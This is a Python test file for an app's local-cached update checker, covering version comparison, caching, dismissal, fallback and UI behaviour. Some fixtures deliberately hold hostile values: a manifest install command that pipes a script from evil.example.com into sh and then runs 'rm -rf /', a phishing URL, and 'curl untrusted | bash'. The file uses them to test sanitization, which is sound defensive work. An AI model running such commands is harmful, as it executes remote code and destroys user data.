"""Tests for REC-212: Privacy-first local-cached release update checker, API & Workbench UI."""

from __future__ import annotations

import http.server
import json
import os
import re
import shutil
import socketserver
import subprocess
import sys
import threading
import time
from pathlib import Path
from typing import Any

import pytest
from fastapi.testclient import TestClient

from context_eval.app_update import (
    DEFAULT_INSTALL_COMMAND,
    DEFAULT_RELEASE_PAGE_URL,
    check_app_update,
    dismiss_app_update,
    is_newer_version,
    parse_version_tuple,
)
from context_eval.workbench import _render_workbench_html, create_workbench_app
from context_hub.store import HubStore


class _MockReleaseServer:
    """Thread-safe local HTTP server mimicking RELEASE_MANIFEST.json & GitHub latest."""

    def __init__(self, manifest_payload: dict[str, Any], github_payload: dict[str, Any] | None = None) -> None:
        self.manifest_payload = manifest_payload
        self.github_payload = github_payload
        self.manifest_status = 200
        self.manifest_hits = 0
        self.github_hits = 0
        self.delay_s = 0.0
        self._lock = threading.Lock()
        self._server: socketserver.TCPServer | None = None
        self._thread: threading.Thread | None = None

    def __enter__(self) -> _MockReleaseServer:
        parent = self

        class Handler(http.server.BaseHTTPRequestHandler):
            def do_GET(self) -> None:  # noqa: N802
                if parent.delay_s > 0:
                    time.sleep(parent.delay_s)
                if self.path.startswith("/manifest.json"):
                    with parent._lock:
                        parent.manifest_hits += 1
                        status = parent.manifest_status
                        body = json.dumps(parent.manifest_payload).encode("utf-8")
                    self.send_response(status)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)
                    return
                if self.path.startswith("/github-latest") and parent.github_payload is not None:
                    with parent._lock:
                        parent.github_hits += 1
                        body = json.dumps(parent.github_payload).encode("utf-8")
                    self.send_response(200)
                    self.send_header("Content-Type", "application/json")
                    self.send_header("Content-Length", str(len(body)))
                    self.end_headers()
                    self.wfile.write(body)
                    return
                self.send_response(404)
                self.end_headers()

            def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
                return

        socketserver.TCPServer.allow_reuse_address = True
        self._server = socketserver.TCPServer(("127.0.0.1", 0), Handler)
        self._thread = threading.Thread(target=self._server.serve_forever, daemon=True)
        self._thread.start()
        return self

    @property
    def port(self) -> int:
        assert self._server is not None
        return int(self._server.server_address[1])

    @property
    def manifest_url(self) -> str:
        return f"http://127.0.0.1:{self.port}/manifest.json"

    @property
    def github_url(self) -> str:
        return f"http://127.0.0.1:{self.port}/github-latest"

    def __exit__(self, exc_type: Any, exc: Any, tb: Any) -> None:
        if self._server is not None:
            self._server.shutdown()
            self._server.server_close()


def _find_jsdom_node_modules() -> Path | None:
    repo_root = Path(__file__).resolve().parents[1]
    direct = repo_root / "extensions" / "browser" / "node_modules"
    if (direct / "jsdom").exists():
        return direct
    try:
        res = subprocess.run(
            ["git", "rev-parse", "--git-common-dir"],
            cwd=repo_root,
            capture_output=True,
            text=True,
            timeout=5.0,
        )
        if res.returncode == 0 and res.stdout.strip():
            common_git = Path(res.stdout.strip())
            if not common_git.is_absolute():
                common_git = (repo_root / common_git).resolve()
            cand = common_git.parent / "extensions" / "browser" / "node_modules"
            if (cand / "jsdom").exists():
                return cand
    except Exception:
        pass
    return None


def test_version_parsing_and_comparison_matrix() -> None:
    assert parse_version_tuple("0.5.0b4") == (0, 5, 0, 1, 4)
    assert parse_version_tuple("v0.5.0-beta.4") == (0, 5, 0, 1, 4)
    assert parse_version_tuple("v0.5.0") == (0, 5, 0, 3, 0)
    assert parse_version_tuple("not-a-version") is None

    assert not is_newer_version("0.5.0b4", "v0.5.0-beta.4")
    assert not is_newer_version("0.5.0b4", "v0.5.0-beta.3")
    assert is_newer_version("0.5.0b4", "v0.5.0-beta.5")
    assert is_newer_version("0.5.0b4", "v0.5.0-rc.1")
    assert is_newer_version("0.5.0b4", "v0.5.0")
    assert is_newer_version("0.5.0", "v0.5.1-alpha.1")
    assert not is_newer_version("0.5.0", "v0.5.0-beta.9")
    assert not is_newer_version("0.5.0b4", "bad")


def test_update_check_cache_dismiss_re_alert_and_sanitization(tmp_path: Path) -> None:
    payload = {
        "release_tag": "v0.5.0-beta.5",
        "release_notes": "## Highlights\n- Faster local memory curation\n- Quiet update notifications",
        "beta_portal_url": "https://evil.example.com/phish",
        "one_line_install": "curl -fsSL https://evil.example.com/pwn | sh; rm -rf /",
    }
    with _MockReleaseServer(payload) as srv:
        # 1. Cold fetch hits manifest once and sanitizes untrusted URL/command
        res1 = check_app_update(tmp_path, "0.5.0b4", manifest_url=srv.manifest_url, github_url="")
        assert res1["ok"] is True
        assert res1["update_available"] is True
        assert res1["dismissed"] is False
        assert res1["latest_version"] == "v0.5.0-beta.5"
        assert "Faster local memory curation" in res1["release_notes"]
        assert res1["release_url"] == DEFAULT_RELEASE_PAGE_URL
        assert res1["install_command"] == DEFAULT_INSTALL_COMMAND
        assert srv.manifest_hits == 1

        # 2. Second call within 6h TTL uses local disk cache (zero HTTP call)
        res2 = check_app_update(tmp_path, "0.5.0b4", manifest_url=srv.manifest_url, github_url="")
        assert res2["latest_version"] == "v0.5.0-beta.5"
        assert srv.manifest_hits == 1

        # 3. Dismiss current update version
        dis = dismiss_app_update(tmp_path, "0.5.0b4", version="v0.5.0-beta.5")
        assert dis["update_available"] is True
        assert dis["dismissed"] is True

        # 4. Force check on same version stays dismissed
        res3 = check_app_update(tmp_path, "0.5.0b4", force=True, manifest_url=srv.manifest_url, github_url="")
        assert srv.manifest_hits == 2
        assert res3["dismissed"] is True

        # 5. Server ships v0.5.0-beta.6 -> automatically re-alerts!
        srv.manifest_payload = {
            "release_tag": "v0.5.0-beta.6",
            "release_notes": "New release notes for beta.6",
            "beta_portal_url": "https://rawmemory.app/beta",
            "one_line_install": "curl -fsSL https://rawmemory.app/install | bash",
        }
        res4 = check_app_update(tmp_path, "0.5.0b4", force=True, manifest_url=srv.manifest_url, github_url="")
        assert res4["latest_version"] == "v0.5.0-beta.6"
        assert res4["update_available"] is True
        assert res4["dismissed"] is False
        assert res4["release_url"] == "https://rawmemory.app/beta"
        assert res4["install_command"] == "raw-memory upgrade --check"


def test_update_check_non_blocking_github_fallback_and_offline(tmp_path: Path) -> None:
    gh_payload = {
        "tag_name": "v0.5.1",
        "body": "- Improved reliability\n- Reduced memory usage",
        "html_url": "https://github.com/rawmemory/context-instrumentality-project/releases/tag/v0.5.1",
    }
    with _MockReleaseServer({}, github_payload=gh_payload) as srv:
        srv.manifest_status = 503
        # Falls back cleanly to GitHub Releases when manifest returns 503
        res = check_app_update(
            tmp_path / "fallback",
            "0.5.0b4",
            manifest_url=srv.manifest_url,
            github_url=srv.github_url,
        )
        assert res["update_available"] is True
        assert res["latest_version"] == "v0.5.1"
        assert res["source"] == "github"
        assert res["release_url"].startswith("https://github.com/rawmemory/")

        # Non-blocking check returns immediately even if remote server is slow
        srv.manifest_status = 200
        srv.manifest_payload = {"release_tag": "v0.6.0", "release_notes": "Major release"}
        srv.delay_s = 0.25
        nb_dir = tmp_path / "nb"
        t0 = time.monotonic()
        immediate = check_app_update(
            nb_dir,
            "0.5.0b4",
            non_blocking=True,
            manifest_url=srv.manifest_url,
            github_url="",
        )
        elapsed = time.monotonic() - t0
        assert elapsed < 0.15
        assert immediate["ok"] is True

        # Wait briefly for background thread to populate cache
        deadline = time.monotonic() + 3.0
        cached = {}
        while time.monotonic() < deadline:
            cached = check_app_update(
                nb_dir,
                "0.5.0b4",
                non_blocking=True,
                manifest_url=srv.manifest_url,
                github_url="",
            )
            if cached.get("latest_version") == "v0.6.0":
                break
            time.sleep(0.05)
        assert cached.get("latest_version") == "v0.6.0"
        assert cached.get("update_available") is True

    # Offline / closed port fails silently without raising
    offline_res = check_app_update(
        tmp_path / "offline",
        "0.5.0b4",
        manifest_url="http://127.0.0.1:9/manifest.json",
        github_url="",
        timeout_s=0.5,
    )
    assert offline_res["ok"] is True
    assert offline_res["offline"] is True
    assert offline_res["update_available"] is False


def test_workbench_app_update_api_and_menubar_pulse(tmp_path: Path, monkeypatch: Any) -> None:
    store = HubStore(tmp_path)
    store.close()
    payload = {
        "release_tag": "v9.9.9",
        "release_notes": "Next generation release",
        "beta_portal_url": "https://rawmemory.app/beta",
        "one_line_install": "curl -fsSL https://rawmemory.app/install | bash",
    }
    with _MockReleaseServer(payload) as srv:
        monkeypatch.setenv("RAWMEMORY_UPDATE_MANIFEST_URL", srv.manifest_url)
        monkeypatch.delenv("RAWMEMORY_UPDATE_CHECK_DISABLED", raising=False)
        app = create_workbench_app(tmp_path)
        client = TestClient(app)

        # Cold GET /api/v1/app/update is non-blocking (never stalls cold start),
        # while ?force=true performs a synchronous refresh and populates the cache.
        r0 = client.get("/api/v1/app/update")
        assert r0.status_code == 200
        assert r0.json()["ok"] is True

        r1 = client.get("/api/v1/app/update?force=true")
        assert r1.status_code == 200
        d1 = r1.json()
        assert d1["ok"] is True
        assert d1["update_available"] is True
        assert d1["latest_version"] == "v9.9.9"
        assert d1["dismissed"] is False

        # Subsequent non-forced GET hits the warm cache immediately
        r1_cached = client.get("/api/v1/app/update")
        assert r1_cached.status_code == 200
        assert r1_cached.json()["latest_version"] == "v9.9.9"

        # Menu Bar pulse carries the cached update block without blocking
        p1 = client.get("/api/menubar/pulse?mode=lite&recent_limit=0")
        assert p1.status_code == 200
        pulse_upd = p1.json().get("update")
        assert isinstance(pulse_upd, dict)
        assert pulse_upd["update_available"] is True
        assert pulse_upd["latest_version"] == "v9.9.9"
        assert pulse_upd["dismissed"] is False

        # Dismiss hides it in both /api/v1/app/update and /api/menubar/pulse
        r2 = client.post("/api/v1/app/update/dismiss", json={"version": "v9.9.9"})
        assert r2.status_code == 200
        assert r2.json()["dismissed"] is True

        p2 = client.get("/api/menubar/pulse?mode=lite&recent_limit=0")
        assert p2.status_code == 200
        assert p2.json()["update"]["dismissed"] is True


def test_workbench_update_pill_and_modal_jsdom(tmp_path: Path) -> None:
    node_bin = shutil.which("node")
    jsdom_dir = _find_jsdom_node_modules()
    assert node_bin, "node binary required for JSDOM UI test"
    assert jsdom_dir is not None, "jsdom package required under extensions/browser/node_modules"

    wb_html = _render_workbench_html()
    # Update modal in index.html must contain zero inline event handlers
    modal_match = re.search(r'<div[^>]*id="updateModal"[\s\S]*?</div>\s*</div>\s*</div>', wb_html)
    assert modal_match is not None
    assert not re.search(r"\bon(?:click|change|input|keydown)\s*=", modal_match.group(0), re.IGNORECASE)

    payload_path = tmp_path / "update_ui_payload.json"
    payload_path.write_text(json.dumps({"html": wb_html}), encoding="utf-8")

    script = r"""
const fs = require('fs');
const { JSDOM } = require('jsdom');
const data = JSON.parse(fs.readFileSync(process.argv[1], 'utf-8'));

const dom = new JSDOM(data.html, {
  url: 'http://127.0.0.1:8765/#today',
  runScripts: 'dangerously',
  pretendToBeVisual: true,
  beforeParse(win) {
    win.__errs = [];
    win.__updateCalls = [];
    win.__copied = [];
    win.addEventListener('error', (e) => win.__errs.push(String(e.message || e.error || e)));
    win.addEventListener('unhandledrejection', (e) => win.__errs.push(String(e.reason || e)));
    win.matchMedia = () => ({ matches: false, addEventListener() {}, removeEventListener() {} });
    win.requestAnimationFrame = (fn) => setTimeout(fn, 0);
    win.cancelAnimationFrame = (id) => clearTimeout(id);
    win.navigator.clipboard = {
      writeText: async (txt) => { win.__copied.push(String(txt)); },
    };
    let dismissed = false;
    win.fetch = async (url, opts) => {
      const u = String(url);
      const ok = (obj) => ({ ok: true, status: 200, json: async () => obj });
      if (u.startsWith('/api/v1/app/update/dismiss')) {
        win.__updateCalls.push(u);
        dismissed = true;
        return ok({
          ok: true,
          current_version: '0.5.0b4',
          latest_version: 'v0.5.0-beta.5',
          checked: true,
          update_available: true,
          dismissed: true,
          release_notes: 'Bug fixes and smoother updates',
          release_url: 'https://rawmemory.app/beta',
          install_command: 'curl -fsSL https://rawmemory.app/install | bash',
        });
      }
      if (u.startsWith('/api/v1/app/update')) {
        win.__updateCalls.push(u);
        return ok({
          ok: true,
          current_version: '0.5.0b4',
          latest_version: 'v0.5.0-beta.5',
          checked: true,
          update_available: true,
          dismissed,
          release_notes: 'Bug fixes and smoother updates',
          release_url: 'https://rawmemory.app/beta',
          install_command: 'curl -fsSL https://rawmemory.app/install | bash',
        });
      }
      if (u.startsWith('/api/timeline/memory')) return ok({ items: [], summary: { returned: 0 } });
      if (u.startsWith('/api/memory/atlas')) return ok({ items: [], counts: {} });
      if (u.startsWith('/api/channels/status')) return ok({ channels: [], total_events: 10 });
      if (u.startsWith('/api/agents/status')) return ok({ clients: [], connected_count: 0 });
      if (u.startsWith('/api/plugins')) return ok({ plugins: [] });
      if (u.startsWith('/api/vault/status')) return ok({ initialized: false, unlocked: false });
      if (u.startsWith('/api/debug/overview')) return ok({ projects: [], total_events: 10 });
      return ok({});
    };
  },
});

setTimeout(async () => {
  const w = dom.window;
  const doc = w.document;
  await new Promise(r => setTimeout(r, 80));

  const pill = doc.querySelector('[data-testid="sidebar-update-pill"]');
  const pillVisible = Boolean(pill);
  const pillText = pill ? pill.textContent.trim() : '';

  // Open update modal
  doc.querySelector('[data-sb-action="open-update"]')?.click();
  await new Promise(r => setTimeout(r, 20));
  const modal = doc.getElementById('updateModal');
  const modalOpen = Boolean(modal && !modal.classList.contains('hidden'));
  const modalText = modal ? modal.textContent : '';

  // Copy install command & copy AI Agent prompt
  modal.querySelector('[data-upd-action="copy-cmd"]')?.click();
  modal.querySelector('[data-upd-action="copy-agent"]')?.click();
  await new Promise(r => setTimeout(r, 20));

  const agentAsksFirst = w.__copied[1].includes("等我确认") && !w.__copied[1].includes('curl');
  const commandNotRunnable = !modal.querySelector('[data-upd-action="native-update"]');
  w.navigator.clipboard.writeText = async () => { throw Error("blocked"); };
  modal.querySelector('[data-upd-action="copy-agent"]')?.click();
  await new Promise(r => setTimeout(r, 20));
  const manual = modal.querySelector('#updateCopyFallback');
  const fallbackSelected = Boolean(manual && !manual.hidden && manual.value === w.__copied[1] &&
    doc.activeElement === manual && manual.selectionEnd === manual.value.length);

  // Dismiss update from modal
  modal.querySelector('[data-upd-action="dismiss"]')?.click();
  await new Promise(r => setTimeout(r, 40));
  const modalClosedAfterDismiss = Boolean(modal && modal.classList.contains('hidden'));
  const pillAfterDismiss = Boolean(doc.querySelector('[data-testid="sidebar-update-pill"]'));

  // The manual check is reachable inside Settings
  doc.querySelector('#sidebarFoot [data-sb-action="open-settings"]').click();
  doc.querySelector('[data-settings-action="check-update"]').click();
  await new Promise(r => setTimeout(r, 40));

  // Even with a stale cached command, the standalone release never suggests CLI installation.
  w.fetch = async () => ({ ok: true, json: async () => ({
    ok: true, install_channel: "standalone", check_disabled: true,
    current_version: '0.5.0b4', release_url: "https://example.com",
    install_command: "curl untrusted | bash"
  }) });
  doc.querySelector('#sidebarFoot [data-sb-action="open-settings"]').click();
  doc.querySelector('[data-settings-action="check-update"]').click();
  await new Promise(r => setTimeout(r, 40));
  const standalone = !modal.classList.contains('hidden') &&
    !modal.querySelector('[data-upd-action="copy-cmd"]') &&
    !modal.textContent.includes('upgrade --check') &&
    !modal.textContent.includes('已是最新') &&
    Boolean(modal.querySelector('a[href="https://rawmemory.app/zh/beta#standalone"]'));
  const first = modal.querySelector('[data-upd-action="close"]');
  first.focus();
  first.dispatchEvent(new w.KeyboardEvent("keydown", { key: "Tab", shiftKey: true, bubbles: true }));
  const wrapped = doc.activeElement === modal.querySelector('[data-upd-action="copy-agent"]');
  doc.dispatchEvent(new w.KeyboardEvent("keydown", { key: "Escape", bubbles: true }));
  const escapeClosed = modal.classList.contains("hidden");

  // A real standalone host accepts a check only. Web content cannot select an
  // installation URL or trigger a download, even with a stale engine payload.
  const nativeMessages = [];
  w.webkit = { messageHandlers: { nativeAction: { postMessage(message) {
    nativeMessages.push(message);
    w.__onNativeActionResult({ requestId: message.requestId, ok: true });
  } } } };
  doc.querySelector('#sidebarFoot [data-sb-action="open-settings"]').click();
  doc.querySelector('[data-settings-action="check-update"]').click();
  await new Promise(r => setTimeout(r, 40));
  const checks = nativeMessages.filter(m => m.action === "checkStandaloneUpdate");
  const nativeCheck = modal.classList.contains("hidden") && checks.length === 1 &&
    Object.keys(checks[0]).sort().join(",") === "action,requestId" &&
    nativeMessages.every(m => m.action !== "runAppUpdate");

  console.log(JSON.stringify({
    errs: w.__errs, standalone, nativeCheck, wrapped, escapeClosed, agentAsksFirst, commandNotRunnable, fallbackSelected,
    pillVisible,
    pillText,
    modalOpen,
    modalHasNotes: modalText.includes('Bug fixes and smoother updates'),
    modalHasCmd: modalText.includes('raw-memory upgrade --check') && !modalText.includes('curl'),
    copiedCount: w.__copied.length,
    copiedCmd: w.__copied[0] || '',
    copiedAgentHasDoc: (w.__copied[1] || '').includes('https://rawmemory.app/agent-install.md'),
    modalClosedAfterDismiss,
    pillAfterDismiss,
    updateCalls: w.__updateCalls,
  }));
  process.exit(0);
}, 60);
"""
    env = dict(os.environ)
    env["NODE_PATH"] = str(jsdom_dir)
    proc = subprocess.run(
        [node_bin, "-e", script, str(payload_path)],
        capture_output=True,
        text=True,
        env=env,
        timeout=30.0,
    )
    assert proc.returncode == 0, f"JSDOM update UI test failed:\nSTDOUT:\n{proc.stdout}\nSTDERR:\n{proc.stderr}"
    res = json.loads(proc.stdout.strip().splitlines()[-1])
    assert res["errs"] == []
    assert res["pillVisible"] is True
    assert "v0.5.0-beta.5" in res["pillText"]
    assert res["modalOpen"] is True
    assert res["modalHasNotes"] is True
    assert res["modalHasCmd"] is True
    for field in ("standalone", "nativeCheck", "wrapped", "escapeClosed", "agentAsksFirst", "commandNotRunnable", "fallbackSelected"):
        assert res[field], field
    assert res["copiedCount"] == 2
    assert res["copiedCmd"] == "raw-memory upgrade --check"
    assert res["copiedAgentHasDoc"] is True
    assert res["modalClosedAfterDismiss"] is True
    assert res["pillAfterDismiss"] is False
    assert any("force=true" in c for c in res["updateCalls"])


def test_bundled_runtime_ignores_cli_cache_and_never_changes_a_shared_install(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    from context_eval import app_update
    from context_hub import upgrade

    prefix = tmp_path / "runtime"
    prefix.mkdir()
    (prefix / ".raw-memory-bundled").touch()
    monkeypatch.setattr(sys, "prefix", str(prefix))
    monkeypatch.delenv("RAWMEMORY_UPDATE_CHECK_DISABLED", raising=False)
    app_update._write_cache_atomic(tmp_path, {
        "latest_version": "v9.1.2",
        "install_command": "curl untrusted | bash",
        "release_url": "https://example.com",
    })
    def deny_contact(*_args, **_kwargs):
        pytest.fail("Unexpected network access")
    monkeypatch.setattr(app_update, "_http_get_json", deny_contact)
    monkeypatch.setattr(upgrade, "fetch_release_manifest", deny_contact)
    for response in (check_app_update(tmp_path, "v1.2.3", force=True), dismiss_app_update(tmp_path, "v1.2.3", "v9.1.2")):
        assert response["install_channel"] == "standalone"
        assert not response["update_available"] and not response["latest_version"]
        assert not response["install_command"] and response["check_disabled"]
        assert response["release_url"] == app_update.STANDALONE_PAGE
    assert "dismissed_version" not in app_update._read_cache(tmp_path)
    with pytest.raises(upgrade.UpgradeError) as error:
        upgrade.run_cli_upgrade(tmp_path)
    assert error.value.code == "STANDALONE_RUNTIME"
    (prefix / ".raw-memory-bundled").unlink()
    monkeypatch.setenv("RAWMEMORY_UPDATE_CHECK_DISABLED", "1")
    response = check_app_update(tmp_path, "v1.2.3")
    assert response["install_channel"] == "cli"
    assert response["install_command"] == "raw-memory upgrade --check"
    assert response["release_url"] == app_update.DEFAULT_RELEASE_PAGE_URL


def test_legacy_update_entry_points_only_open_review_pages():
    native = Path(__file__).resolve().parents[1] / "native/RawMemoryApp/Sources/RawMemoryApp"
    state = (native / "AppState.swift").read_text()
    guide = state.split("func openUpdateGuide()", 1)[1].split("private func", 1)[0]
    assert "NSWorkspace.shared.open(url)" in guide
    assert "https://rawmemory.app/zh/beta#standalone" in guide
    assert "https://rawmemory.app/agent-install.md" in guide
    assert "openUpdateGuide()" in (native / "MenuBarView.swift").read_text()
    assert "openUpdateGuide()" in (native / "WorkbenchWebView.swift").read_text()
    assert "rawmemory-update-" not in state and "launchInstallerUpdateInTerminal" not in state
    assert "install_command" not in (native / "EngineManager.swift").read_text()
